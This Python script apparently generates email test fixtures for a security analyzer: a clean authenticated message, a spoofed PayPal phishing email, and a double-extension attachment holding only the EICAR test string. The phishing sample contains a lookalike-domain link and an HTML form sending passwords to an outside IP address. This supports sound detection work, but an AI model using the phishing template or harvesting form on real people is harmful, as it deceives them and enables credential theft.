#!/usr/bin/env python3
"""Generate sample .eml files for testing (all harmless).

    python scripts/make_samples.py [output_dir]      # default: tests/fixtures

Creates:
  clean.eml                  a legitimate message that passes SPF/DKIM/DMARC
  phishing_spoofed.eml       spoofed headers, lookalike domain, deceptive links, urgency language
  malicious_attachment.eml   a "double extension" attachment carrying ONLY the harmless EICAR test string
No real malware is produced. The links point to reserved/unregistered-looking names and are never contacted.
"""
from __future__ import annotations

import sys
from email.message import EmailMessage
from pathlib import Path

# The standard anti-virus test string (https://www.eicar.org/) - harmless by design.
EICAR = b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"


def build_clean() -> bytes:
    """A normal, fully authenticated message."""
    msg = EmailMessage()
    msg["Received"] = ("from mx1.example.org (mx1.example.org [93.184.216.34]) by mail.corp.test "
                       "(Postfix) with ESMTPS id AA11; Tue, 17 Nov 2026 09:00:07 +0000")
    msg["Received"] = ("from smtp.example.org (smtp.example.org [10.1.1.5]) by mx1.example.org (Postfix) "
                       "with ESMTP id BB22; Tue, 17 Nov 2026 09:00:03 +0000")
    msg["Authentication-Results"] = ("mail.corp.test; spf=pass smtp.mailfrom=example.org; dkim=pass header.d=example.org; "
                                     "dmarc=pass header.from=example.org")
    msg["Return-Path"] = "<alice@example.org>"
    msg["From"] = "Alice Smith <alice@example.org>"
    msg["To"] = "bob@corp.test"
    msg["Subject"] = "Meeting notes from Tuesday"
    msg["Date"] = "Tue, 17 Nov 2026 09:00:00 +0000"
    msg["Message-ID"] = "<clean-001@example.org>"
    msg.set_content("Hi Bob,\n\nThe notes are in the team wiki: https://example.org/wiki/notes\n\nThanks,\nAlice\n")
    return msg.as_bytes()


def build_phishing() -> bytes:
    """Spoofed sender, failed authentication, lookalike link, IP-based link and credential-harvesting text."""
    msg = EmailMessage()
    msg["Received"] = ("from mail.mx-corp.test (mail.mx-corp.test [198.18.0.9]) by gateway.corp.test with ESMTP "
                       "id CC33; Wed, 18 Nov 2026 03:15:40 +0000")
    msg["Received"] = ("from [45.9.148.12] (unknown [45.9.148.12]) by mail.mx-corp.test with SMTP "
                       "id DD44; Wed, 18 Nov 2026 03:15:12 +0000")
    msg["Authentication-Results"] = ("gateway.corp.test; spf=fail smtp.mailfrom=mailer.badhost.test; dkim=none; "
                                     "dmarc=fail header.from=gmail.com")
    msg["Return-Path"] = "<bounce@mailer.badhost.test>"
    msg["From"] = '"PayPal Security Team" <paypal.support.9921@gmail.com>'
    msg["Reply-To"] = "recovery@paypa1-secure-login.xyz"
    msg["To"] = "victim@corp.test"
    msg["Subject"] = "URGENT: Your account has been suspended - action required"
    msg["Date"] = "Wed, 18 Nov 2026 03:15:00 +0000"
    msg["Message-ID"] = "<phish-001@badhost.test>"
    msg.set_content(
        "Dear customer,\n\nWe detected unusual activity on your account. Your account will be suspended within 24 hours.\n"
        "Please verify your account and confirm your password: hxxp://paypa1-secure-login[.]xyz/verify\n")
    msg.add_alternative(
        "<html><body><p>Dear customer,</p><p>We detected <b>unusual activity</b>. "
        "<a href='http://paypa1-secure-login.xyz/verify?id=77'>https://www.paypal.com/security</a></p>"
        "<form action='http://185.220.101.77/collect.php' method='post'><input name='password'></form>"
        "<p>Your account will be suspended within 24 hours. Please verify your account.</p></body></html>",
        subtype="html")
    return msg.as_bytes()


def build_malicious_attachment() -> bytes:
    """A 'invoice.pdf.exe' attachment whose content is the EICAR test string."""
    msg = EmailMessage()
    msg["Received"] = ("from relay.example.net (relay.example.net [93.184.216.40]) by mail.corp.test with ESMTP "
                       "id EE55; Thu, 19 Nov 2026 10:00:09 +0000")
    msg["Authentication-Results"] = ("mail.corp.test; spf=pass smtp.mailfrom=example.net; dkim=pass header.d=example.net; "
                                     "dmarc=pass header.from=example.net")
    msg["Return-Path"] = "<accounts@example.net>"
    msg["From"] = "Accounts <accounts@example.net>"
    msg["To"] = "bob@corp.test"
    msg["Subject"] = "Invoice 2026-11-0042"
    msg["Date"] = "Thu, 19 Nov 2026 10:00:00 +0000"
    msg["Message-ID"] = "<att-001@example.net>"
    msg.set_content("Please find the invoice attached.\n")
    msg.add_attachment(EICAR, maintype="application", subtype="octet-stream", filename="invoice.pdf.exe")
    return msg.as_bytes()


SAMPLES = {
    "clean.eml": build_clean,
    "phishing_spoofed.eml": build_phishing,
    "malicious_attachment.eml": build_malicious_attachment,
}


def main(out_dir: Path) -> None:
    """Write all samples into ``out_dir``."""
    out_dir.mkdir(parents=True, exist_ok=True)
    for name, builder in SAMPLES.items():
        (out_dir / name).write_bytes(builder())
        print(f"wrote {out_dir / name}")


if __name__ == "__main__":
    default = Path(__file__).resolve().parent.parent / "tests" / "fixtures"
    main(Path(sys.argv[1]) if len(sys.argv) > 1 else default)
